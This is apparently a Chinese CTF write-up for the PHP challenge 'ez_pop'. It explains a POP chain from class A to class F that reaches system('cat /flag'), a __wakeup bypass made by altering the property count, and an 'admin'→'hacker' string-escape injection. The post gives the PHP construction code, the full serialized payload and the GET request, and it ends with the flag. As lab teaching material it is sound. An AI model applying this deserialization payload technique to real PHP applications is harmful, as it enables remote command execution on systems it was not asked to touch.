---
title: ez_pop
categories:
  - 2026极客
  - Web
tags:
  - PHP
  - 反序列化
  - POP链
  - 字符串逃逸
description: web 中等
abbrlink: 7362ade1
date: 2026-12-20 20:55:00
---

<!-- more -->

## 1. 源码信息

- 题目直接高亮源码，共 `A`–`F` 六个类
- 入口接收 GET 参数 `user`、`sign`，`new A($u, $s)` 后 `serialize`，再 `filter`，最后 `unserialize`
- `filter` 对整条序列化串做 `str_replace("admin", "hacker", $data)`，`admin` 5 字节，`hacker` 6 字节
- 题目提示利用顺序从上往下，即 `A` → `B` → `C` → `D` → `E` → `F`
- `F` 的 `flag_trigger` 是私有属性，`__set` 在属性名为 `flag_trigger` 时执行 `system($value)`
- `E::__get` 只要 `sink` 是 `F` 实例，就执行 `$this->sink->flag_trigger = $this->cmd`

## 2. POP 链

- 终点是 `F::__set` 的 `system`，把 `E->sink` 指向 `F`，`E->cmd` 写 `cat /flag`
- 往上依次接 `D->next = E`、`C->target = D`、`B->action = C`
- `A` 的 `sign` 放 `B`，`A` 析构时把 `sign` 当字符串使用，触发 `B::__toString`，链启动
- 构造代码（类定义照抄题目源码）：

```php
$f = new F();

$e = new E();
$e->sink = $f;
$e->cmd = 'cat /flag';

$d = new D();
$d->next = $e;
$d->property = 'dont know';

$c = new C();
$c->target = $d;
$c->method = 'noneed';

$b = new B();
$b->action = $c;

$a = new A('admin', $b);
echo serialize($a);
```

- `F::$flag_trigger` 是私有属性，类外赋不了值，序列化里保持默认 `N;`，执行时由 `E` 写进去
- `B` 有 `__wakeup`，把 `O:1:"B":1:` 改成 `O:1:"B":2:` 且只给 `action` 一个属性，属性个数对不上时 `__wakeup` 不触发，`__destruct` 仍会执行
- 私有属性键名要补类名两侧的 `\0`，共 15 字节：`\0F\0flag_trigger`，放进 URL 时把 `\0` 换成 `%00`
- 改完后的 `B` 对象串：

```text
O:1:"B":2:{s:6:"action";O:1:"C":2:{s:6:"target";O:1:"D":2:{s:4:"next";O:1:"E":2:{s:4:"sink";O:1:"F":1:{s:15:"\0F\0flag_trigger";N;}s:3:"cmd";s:9:"cat /flag";}s:8:"property";s:9:"dont know";}s:6:"method";s:6:"noneed";}}
```

## 3. 字符串逃逸

- 直接把 `B` 对象串填进 `sign`，长度准确，PHP 只当普通字符串读，不会解析成对象
- 在 `sign` 里逃逸也不行：`sign` 是最后一个属性，后面只有 `}`，多出来的属性会让 `A:2` 数量不符；提前闭合 `A` 后新对象落在对象外，被当多余数据忽略
- 所以从第 1 个属性 `user` 逃逸，让逃出来的语法正好占住第 2 个属性槽 `sign`
- 注入串 `R` = `";s:4:"sign";` + `B` 对象串 + `}`，长度 230
- 设前面补 `k` 个 `admin`，服务端序列化的 `user` 声明长度为 `5k + 230`；替换后前段变成 `6k`，取 `k = 230` 时 `5k + 230 = 6k = 1380`
- PHP 按声明长度读完 230 个 `hacker`，紧跟的 `";` 闭合 `user`，后面的 `s:4:"sign";O:1:"B":2:...}` 正好成为 `A` 的第 2 个属性
- 原来自动生成的 `sign` 及其值变成尾部多余数据，被忽略；`sign` 参数随便传 `1`

![构造序列化串](01-serialize-payload.png)

- GET 发送：`user` = 230 个 `admin` + `";s:4:"sign";` + `B` 对象串 + `}`，`sign=1`
- 页面回显 `RCE:`，拿到 flag

![拿到 flag](02-get-flag.png)

`SYC{020d640e-4e2c-4f47-8d88-c6213930c3ca}`
